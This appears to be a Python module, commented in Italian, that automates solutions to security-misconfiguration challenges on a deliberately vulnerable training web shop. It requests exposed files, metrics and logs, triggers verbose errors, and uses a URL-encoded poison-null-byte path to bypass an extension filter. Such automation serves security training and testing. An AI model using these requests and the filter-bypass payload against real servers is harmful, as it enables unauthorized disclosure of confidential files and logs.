"""Challenge del gruppo config (A02 Security Misconfiguration / info_disclosure)."""

from __future__ import annotations

import re

from . import trasporto
from .trasporto import _request, _single_get, _statuses, _url


def _ch_config_confidential_document(origin: str, ip: str, timeout: float) -> str:
    # Directory /ftp esposta: il documento riservato è scaricabile via HTTP.
    return _single_get(origin, ip, timeout, "/ftp/acquisitions.md")


def _ch_config_metrics(origin: str, ip: str, timeout: float) -> str:
    # Endpoint Prometheus /metrics lasciato esposto sull'istanza interna.
    return _single_get(origin, ip, timeout, "/metrics")


def _ch_config_unhandled_error(origin: str, ip: str, timeout: float) -> str:
    # Endpoint inesistente: l'errore non gestito espone dettagli server-side.
    return _single_get(origin, ip, timeout, "/rest/qwertz")


def _ch_config_developer_backup(origin: str, ip: str, timeout: float) -> str:
    # Poison Null Byte URL-encoded (.md come estensione ammessa dal filtro).
    return _single_get(origin, ip, timeout, "/ftp/package.json.bak%2500.md")


def _ch_config_language_file(origin: str, ip: str, timeout: float) -> str:
    # File di traduzione Klingon rimasto accessibile fuori dalla produzione.
    return _single_get(origin, ip, timeout, "/i18n/tlh_AA.json")


def _ch_config_access_log(origin: str, ip: str, timeout: float) -> str:
    # La pagina indica /support/logs: prima la directory, poi il log esposto.
    session = trasporto._new_session()
    listing = _request(session, "GET", _url(origin, "/support/logs/"), ip, timeout)
    codes = [listing.status_code]
    text = getattr(listing, "text", "") or ""
    match = re.search(r"access\.log[^\"'<>\s]*", text)
    filename = match.group(0) if match else "access.log"
    log_resp = _request(
        session, "GET", _url(origin, f"/support/logs/{filename}"), ip, timeout,
    )
    codes.append(log_resp.status_code)
    return _statuses(codes)
